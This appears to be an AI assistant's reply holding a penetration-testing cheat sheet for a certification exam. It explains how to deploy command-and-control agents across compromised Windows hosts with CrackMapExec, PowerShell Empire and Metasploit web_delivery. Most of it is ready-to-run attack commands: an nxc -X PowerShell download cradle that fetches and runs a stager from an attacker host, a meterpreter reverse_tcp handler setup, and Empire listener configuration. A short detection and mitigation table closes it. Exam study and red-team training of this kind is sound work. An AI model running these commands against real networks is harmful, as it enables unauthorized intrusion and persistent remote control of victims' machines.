

---

### 📋 Part 2: The Cheat Sheet

`
---
tags:
  - cpts
  - penetration-testing
  - "Active Directory"
  - "C2"
  - "Post-Exploitation"
date: "2026-09-06"
status: complete
difficulty: intermediate
---

# C2 Framework Integration & Agent Deployment

> **🎯 Objective:** Leverage CrackMapExec to rapidly deploy Command and Control (C2) agents across multiple compromised targets using native modules or manual execution methods.

---

## 📋 Overview

Manually deploying C2 agents is inefficient. CrackMapExec streamlines this by integrating directly with frameworks like PowerShell Empire or by utilizing Metasploit's `web_delivery` module. For custom frameworks, CME's native command execution flags provide a reliable fallback.

**Key Concepts:**
- CME Configuration for External APIs (`cme.conf`)
- Metasploit `web_delivery` Module
- Background Execution (`--no-output`) for Custom Stagers

---

## 🔍 Phase 1: PowerShell Empire Integration

### 1. Configure CME for Empire
Edit `~/.cme/cme.conf` to match your Empire server credentials (default port is 1337).
```ini
[Empire]
api_host = 127.0.0.1
api_port = 1337
username = empireadmin
password = HackTheBoxCME!
```

### 2. Start Empire Listener
In the Empire client, create and start a listener (e.g., named `http` on port `8001`).
```text
(Empire) > uselistener http
(Empire: uselistener/http) > set Host http://<ATTACKER_IP>
(Empire: uselistener/http) > set Port 8001
(Empire: uselistener/http) > execute
```

### 3. Deploy Agent via CME
```bash
# CME fetches the stager from Empire and executes it on the target
nxc smb <target> -u <user> -p '<pass>' -M empire_exec -o LISTENER=http
```

---

## 💥 Phase 2: Metasploit Integration (Web Delivery)

### 1. Configure MSF Web Delivery Handler
Set up the handler to serve the payload and catch the reverse connection.
```text
msf6 > use exploit/multi/script/web_delivery
msf6 > set SRVHOST <ATTACKER_IP>
msf6 > set SRVPORT 8443
msf6 > set target 2                # 2 = PowerShell
msf6 > set payload windows/x64/meterpreter/reverse_tcp
msf6 > set LHOST <ATTACKER_IP>
msf6 > set LPORT 8002
msf6 > run -j                      # Run in background
```
*Note the generated URL (e.g., `http://<ATTACKER_IP>:8443/<random_string>`).*

### 2. Deploy Agent via CME
Pass the MSF-generated URL to the CME `web_delivery` module.
```bash
# Default payload is 64-bit. Use -o PAYLOAD=32 if needed.
nxc smb <target> -u <user> -p '<pass>' -M web_delivery -o URL=http://<ATTACKER_IP>:8443/<random_string>
```

---

## ⚔️ Phase 3: Custom C2 Frameworks (Manual Method)

If your C2 framework lacks a native CME module, use PowerShell execution with a download cradle.

### 1. Host the Stager
```bash
# Host your custom stager (e.g., sliver.ps1) on a local web server
sudo python3 -m http.server 80
```

### 2. Execute via CME
```bash
# Use -X for PowerShell, and CRUCIALLY add --no-output to prevent CME from hanging
nxc smb <target> -u <user> -p '<pass>' -X "IEX(New-Object Net.WebClient).DownloadString('http://<ATTACKER_IP>/sliver.ps1');" --no-output
```
> [!WARNING] The `--no-output` Flag
> C2 stagers typically detach and run in the background. Without `--no-output`, CME will wait indefinitely for a command response that will never arrive, causing the thread to hang.

---

## 🗺️ Exam Mental Model

```text
Have Creds? -> Choose C2 (Empire, MSF, or Custom) -> Setup Listener/Handler -> Get Stager URL/Name -> Execute via CME Module (-M) or Manual (-X --no-output) -> Catch Session.
```

> [!SUCCESS] C2 Deployment Rule of Thumb
> Always use `--no-output` when manually executing PowerShell download cradles via CME. For native integrations, ensure your `cme.conf` credentials perfectly match the C2 server's API credentials.

---

## 🛡️ Defensive Perspective

| Attack / Activity | Detection | Mitigation |
|---|---|---|
| CME C2 Deployment | EDR alerting on `powershell.exe` spawned by `wmiprvse.exe` or `svchost.exe` executing base64-encoded or obfuscated download cradles. | Implement Application Control (AppLocker/WDAC) to block unauthorized PowerShell execution. Monitor for anomalous WMI process creation. |
| Web Delivery Traffic | Network IDS detecting outbound HTTP/HTTPS requests to non-standard ports (e.g., 8443) followed by immediate reverse TCP connections. | Enforce strict egress filtering. Block outbound connections to known malicious infrastructure or unapproved ports. |
| Empire API Abuse | Unusual local network traffic on port 1337 between the CME host and the Empire server. | Segment C2 infrastructure. Monitor for unauthorized modifications to `cme.conf`. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. The `empire_exec` module requires syncing credentials between `~/.cme/cme.conf` and the Empire server.
> 2. Metasploit's `web_delivery` module (target 2) is the most reliable way to bridge CME and MSF.
> 3. When manually executing custom C2 stagers via `-X`, **always** append `--no-output` to prevent CME threads from hanging.
> 4. CME modules like `web_delivery` default to 64-bit payloads; specify `-o PAYLOAD=32` if targeting older systems.

---

## 🔗 Related Topics

- [[Post-Exploitation: PowerShell Empire]]
- [[Post-Exploitation: Metasploit Web Delivery]]
- [[Evasion: AMSI Bypass & Obfuscation]]
- [[Active Directory: Lateral Movement via C2]]

---

## 🧪 Practice

- [ ] Configure `cme.conf` to connect to a local PowerShell Empire server and deploy an agent using `-M empire_exec`.
- [ ] Set up a Metasploit `web_delivery` handler and successfully catch a Meterpreter session triggered by CME.
- [ ] Host a custom PowerShell script on a Python web server and execute it on a target using `-X` and `--no-output`.
```

Let me know if you are ready to move on to the final section on **Integrating CrackMapExec with BloodHound**, or if you want to dive deeper into how the `web_delivery` module obfuscates its payload!